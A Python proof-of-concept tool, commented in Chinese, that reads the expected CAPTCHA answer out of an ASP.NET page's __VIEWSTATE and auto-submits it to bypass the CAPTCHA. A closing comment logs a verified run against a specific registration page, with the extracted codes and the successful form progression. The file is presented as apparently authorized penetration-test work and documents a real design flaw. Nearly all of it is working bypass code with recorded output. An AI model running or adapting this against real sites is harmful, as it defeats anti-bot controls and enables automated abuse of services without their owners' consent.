#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ASP.NET WebForms: 从 __VIEWSTATE 明文读出图形验证码期望值并可直接提交过码。
仅用于授权测试。用法:
  python3 aspnet_viewstate_captcha.py <URL>                       # 只读码
  python3 aspnet_viewstate_captcha.py <URL> --post \
      --field 'a=b' --field 'c=d' --success-text 'Paso 2'         # 读码+提交+判定
  python3 aspnet_viewstate_captcha.py <URL> --field ... --wrong   # 阴性对照(投错值)
"""
import argparse, base64, re, sys, urllib.parse

import requests   # 本机有 fake-ip/企业代理时必须 trust_env=False

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# 该注册向导里的验证码控件；别的站点换成自己的控件名
# 常见形态: ctl00_MainHolder_Step1Control_CapchaValidatortext / ..._CaptchaValidatortext
MARKERS = ["CapchaValidatortext", "CaptchaValidatortext",
           "CaptchaText", "CaptchaAnswer", "CaptchaCode"]


def b64d(s: str) -> bytes:
    s = urllib.parse.unquote(s.strip())
    s += "=" * (-len(s) % 4)
    return base64.b64decode(s)


def hidden(html: str, name: str) -> str:
    for pat in (r'id="%s"[^>]*value="([^"]*)"', r'name="%s"[^>]*value="([^"]*)"'):
        m = re.search(pat % re.escape(name), html)
        if m:
            return m.group(1)
    return ""


def read_captcha(vs_b64: str):
    """从 ViewState 的 LosFormatter 字节流里取标记后面的明文字符串。
    观测到的结构: <marker>\x05<len><value bytes>，前面的 0x05 为类型/前导字节。"""
    raw = b64d(vs_b64)
    for mk in MARKERS:
        i = raw.find(mk.encode())
        if i < 0:
            continue
        p = i + len(mk)
        # 优先: marker 后第 2 字节 = 长度，随后是明文
        for off in (1, 2, 3):
            try:
                n = raw[p + off]
                v = raw[p + off + 1: p + off + 1 + n]
            except IndexError:
                continue
            if 1 <= n <= 16 and len(v) == n and re.fullmatch(rb'[A-Za-z0-9]+', v):
                return mk, v.decode()
        # 兜底: 取紧随其后第一段连续可打印串
        m = re.match(rb'[\x20-\x7e]{1,16}', raw[p:])
        if m:
            return mk, m.group(0).decode()
    return None, None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("--post", action="store_true", help="读码后直接提交")
    ap.add_argument("--field", action="append", default=[],
                    help="额外表单字段 name=value，可多次")
    ap.add_argument("--success-text", default=None,
                    help="提交成功的正文特征串（如 'Paso 2'）")
    ap.add_argument("--wrong", action="store_true",
                    help="阴性对照：故意投错误验证码")
    a = ap.parse_args()

    s = requests.Session()
    s.trust_env = False          # 关键: 绕开本机代理，避免拿到代理页假 200
    hdr = {"User-Agent": UA}

    r = s.get(a.url, headers=hdr, timeout=30, verify=False)
    print(f"[GET] {r.status_code} len={len(r.content)} ct={r.headers.get('Content-Type')}")
    vs = hidden(r.text, "__VIEWSTATE")
    ev = hidden(r.text, "__EVENTVALIDATION")
    gen = hidden(r.text, "__VIEWSTATEGENERATOR")
    if not vs:
        sys.exit("[!] 页面里没有 __VIEWSTATE，目标不是 WebForms 或已被重写")
    print(f"[*] __VIEWSTATE {len(vs)}B, __EVENTVALIDATION {len(ev)}B, GEN={gen}")

    mk, code = read_captcha(vs)
    if not code:
        sys.exit("[!] 未在 ViewState 中定位到验证码明文（可能启用了 ViewState 加密，或控件不在 ViewState 里）")
    print(f"[+] 命中标记 {mk} → 验证码明文 = {code}")

    if not a.post:
        return

    payload = {"__VIEWSTATE": vs, "__EVENTVALIDATION": ev}
    if gen:
        payload["__VIEWSTATEGENERATOR"] = gen
    # 事件目标按页面实际按钮名改
    payload["__EVENTTARGET"] = "ctl00$MainHolder$btnNext"
    for f in a.field:
        k, _, v = f.partition("=")
        payload[k] = v
    # 验证码字段名按页面实际 name 改；这里用观测到的结构
    cap = code
    if a.wrong:
        cap = ("X" * len(code)) if not code[0].isdigit() else ("1" * len(code))
        print(f"[*] 阴性对照: 投错误值 {cap}")
    payload["ctl00$MainHolder$Step1Control$CapchaValidator$TxtCpatcha"] = cap

    r2 = s.post(a.url, data=payload, headers={**hdr,
                "Content-Type": "application/x-www-form-urlencoded",
                "Referer": a.url}, timeout=30, verify=False)
    print(f"[POST] {r2.status_code} len={len(r2.content)}")
    if a.success_text:
        ok = a.success_text in r2.text
        print(f"[{'OK' if ok else 'FAIL'}] 正文含 {a.success_text!r} = {ok}")
    # 错误提示可见性对照
    m = re.search(r'CaptchaErrorValidator[^>]*', r2.text)
    if m:
        print("[*] CaptchaErrorValidator 标签:", m.group(0)[:200])


if __name__ == "__main__":
    main()


# ─────────────────────────────────────────────────────────────
# 实测记录（2026-11-08，task#3 / finding_id=379，已验证）
# 目标路径: /Pages/UsersRegistration/UserRegistrationByQuestions.aspx
# 1) 匿名 GET → 200 / 49737B，__VIEWSTATE ≈ 8384B base64
# 2) base64 解码 → 命中原串（hex）:
#    63 74 6c 30 30 ... 43 61 70 63 68 61 56 61 6c 69 64 61 74 6f 72 74 65 78 74
#    05 05 46 53 36 59 43 16 04 ...
#    ↑ marker   ↑类型 ↑长度=5 ↑明文 "FS6YC"
# 3) 三次独立 GET 的值: XS5HC / FS6YC / JERLX（每次随机 → 是本次会话真值）
# 4) POST TxtCpatcha=FS6YC（+ 原有 __VIEWSTATE / __EVENTVALIDATION）
#    → 200 / 47602B，正文 "Paso 2 de 5"（业务前进）
# 5) 阴性对照: 同会话改投 XS5HCd
#    → CaptchaErrorValidator 由 display:none 变为 style="color:Red;" 可见
#      「Ingrese nuevamente el código」⇒ 服务端确实校验，只是答案随页面下发
# ─────────────────────────────────────────────────────────────